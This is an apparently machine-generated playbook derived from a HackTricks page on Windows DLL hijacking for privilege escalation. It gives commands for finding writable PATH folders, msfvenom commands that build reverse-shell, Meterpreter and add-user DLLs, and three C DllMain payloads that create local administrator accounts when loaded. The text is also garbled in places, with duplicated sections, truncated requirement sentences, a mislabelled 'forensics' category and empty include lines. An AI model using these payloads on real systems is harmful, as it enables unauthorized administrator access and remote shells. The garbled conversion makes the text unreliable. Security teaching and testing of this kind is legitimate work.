# Dll Hijacking

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-2AD1E8388F80EAE4`
> Repository: shishirsub10/hacktricks
> Original path: windows-hardening/windows-local-privilege-escalation/dll-hijacking/README.md
> Source: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/windows-hardening/windows-local-privilege-escalation/dll-hijacking/README.md
> License: custom/see LICENSE
> Validation: unverified
> Verification: imported
> Category: forensics

**Category:** `forensics`
**Subcategory:** `registry_analysis`
**Platform:** Unknown
**Difficulty:** 

## Description

DLL Hijacking involves manipulating a trusted application into loading a malicious DLL. This term encompasses several tactics like DLL Spoofing, Injection, and Side-Loading. It's mainly utilized for code execution, achieving persistence, and, less commonly, privilege escalation. Despite the focus on escalation here, the method of hijacking remains consistent across objectives.

## Concept

DLL Hijacking involves manipulating a trusted application into loading a malicious DLL. This term encompasses several tactics like DLL Spoofing, Injection, and Side-Loading. It's mainly utilized for code execution, achieving persistence, and, less commonly, privilege escalation. Despite the focus on escalation here, the method of hijacking remains consistent across objectives.

## Objective

Reproduce the documented solution for Dll Hijacking and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Several methods are employed for DLL hijacking, each with its effectiveness depending on the application's DLL loading strategy:
- 1. DLL Replacement: Swapping a genuine DLL with a malicious one, optionally using DLL Proxying to preserve the original DLL's functionality.
- 2. DLL Search Order Hijacking: Placing the malicious DLL in a search path ahead of the legitimate one, exploiting the application's search pattern.
- 3. Phantom DLL Hijacking: Creating a malicious DLL for an application to load, thinking it's a non-existent required DLL.
- 4. DLL Redirection: Modifying search parameters like %PATH% or .exe.manifest / .exe.local files to direct the application to the malicious DLL.
- 5. WinSxS DLL Replacement: Substituting the legitimate DLL with a malicious counterpart in the WinSxS directory, a method often associated with DLL side-loading.
- 6. Relative Path DLL Hijacking: Placing the malicious DLL in a user-controlled directory with the copied application, resembling Binary Proxy Execution techniques.

## Tools

file

## Phases

### privilege_escalation: Escalating Privileges

Requirements: Identify a process that operates or will operate under different privileges (horizontal or lateral movement), which is lacking a DLL. Ensure write access is available for any directory in which the DLL will be searched for. This location might be the directory of the executable or a directory within the system path. Yeah, the requisites are complicated to find as by default it's kind of weird to find a privileged executable missing a dll and it's even more weird to have write permi

```bash
accesschk.exe -dqv "C:\Python27"
icacls "C:\Python27"
```

### privilege_escalation: Escalating Privileges (command 2)

Requirements: Identify a process that operates or will operate under different privileges (horizontal or lateral movement), which is lacking a DLL. Ensure write access is available for any directory in which the DLL will be searched for. This location might be the directory of the executable or a directory within the system path. Yeah, the requisites are complicated to find as by default it's kind of weird to find a privileged executable missing a dll and it's even more weird to have write permi

```bash
for %%A in ("%path:;=";"%") do ( cmd.exe /c icacls "%%~A" 2>nul | findstr /i "(F) (M) (W) :\" | findstr /i ":\\ everyone authenticated users todos %username%" && echo. )
```

### privilege_escalation: Escalating Privileges (command 3)

Requirements: Identify a process that operates or will operate under different privileges (horizontal or lateral movement), which is lacking a DLL. Ensure write access is available for any directory in which the DLL will be searched for. This location might be the directory of the executable or a directory within the system path. Yeah, the requisites are complicated to find as by default it's kind of weird to find a privileged executable missing a dll and it's even more weird to have write permi

```c
dumpbin /imports C:\path\Tools\putty\Putty.exe
dumpbin /export /path/file.dll
```

### analysis: **Meterpreter**

Get rev shell (x64): Get a meterpreter (x86): Create a user (x86 I didn't see a x64 version):

```bash
msfvenom -p windows/x64/shell/reverse_tcp LHOST={target_ip} LPORT=4444 -f dll -o msf.dll
```

### analysis: **Meterpreter** (command 2)

Get rev shell (x64): Get a meterpreter (x86): Create a user (x86 I didn't see a x64 version):

```bash
msfvenom -p windows/meterpreter/reverse_tcp LHOST={target_ip} LPORT=4444 -f dll -o msf.dll
```

### analysis: **Meterpreter** (command 3)

Get rev shell (x64): Get a meterpreter (x86): Create a user (x86 I didn't see a x64 version):

Documented artifact:
msfvenom -p windows/adduser USER=privesc PASS=Attacker@123 -f dll -o msf.dll

### analysis: Your own

Note that in several cases the Dll that you compile must export several functions that are going to be loaded by the victim process, if these functions doesn't exist the binary won't be able to load them and the exploit will fail.

```c
// Tested in Win10
// i686-w64-mingw32-g++ dll.c -lws2_32 -o srrstr.dll -shared
#include 
BOOL WINAPI DllMain (HANDLE hDll, DWORD dwReason, LPVOID lpReserved){
    switch(dwReason){
        case DLL_PROCESS_ATTACH:
            system("whoami > C:\\users\\username\\whoami.txt");
            WinExec("calc.exe", 0); //This doesn't accept redirections like system
            break;
        case DLL_PROCESS_DETACH:
            break;
        case DLL_THREAD_ATTACH:
            break;
        case DLL_THREAD_DETACH:
            break;
    }
    return TRUE;
}
```

**Fallback:** if these functions doesn't exist the binary won't be able to load them and the exploit will fail.

### analysis: Your own (command 2)

Note that in several cases the Dll that you compile must export several functions that are going to be loaded by the victim process, if these functions doesn't exist the binary won't be able to load them and the exploit will fail.

```c
// For x64 compile with: x86_64-w64-mingw32-gcc windows_dll.c -shared -o output.dll
// For x86 compile with: i686-w64-mingw32-gcc windows_dll.c -shared -o output.dll

#include 
BOOL WINAPI DllMain (HANDLE hDll, DWORD dwReason, LPVOID lpReserved){
    if (dwReason == DLL_PROCESS_ATTACH){
        system("cmd.exe /k net localgroup administrators user /add");
        ExitProcess(0);
    }
    return TRUE;
}
```

**Fallback:** if these functions doesn't exist the binary won't be able to load them and the exploit will fail.

### analysis: Your own (command 3)

Note that in several cases the Dll that you compile must export several functions that are going to be loaded by the victim process, if these functions doesn't exist the binary won't be able to load them and the exploit will fail.

```c
//x86_64-w64-mingw32-g++ -c -DBUILDING_EXAMPLE_DLL main.cpp
//x86_64-w64-mingw32-g++ -shared -o main.dll main.o -Wl,--out-implib,main.a

#include 

int owned()
{
  WinExec("cmd.exe /c net user cybervaca Password01 ; net localgroup administrators cybervaca /add", 0);
  exit(0);
  return 0;
}

BOOL WINAPI DllMain(HINSTANCE hinstDLL,DWORD fdwReason, LPVOID lpvReserved)
{
  owned();
  return 0;
}
```

**Fallback:** if these functions doesn't exist the binary won't be able to load them and the exploit will fail.

## Source

- Repository: `shishirsub10/hacktricks`
- Path: `windows-hardening/windows-local-privilege-escalation/dll-hijacking/README.md`
- Commit: `fcad8c5032a6cd8acbc7efe7ec98c91c36953915`
- URL: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/windows-hardening/windows-local-privilege-escalation/dll-hijacking/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
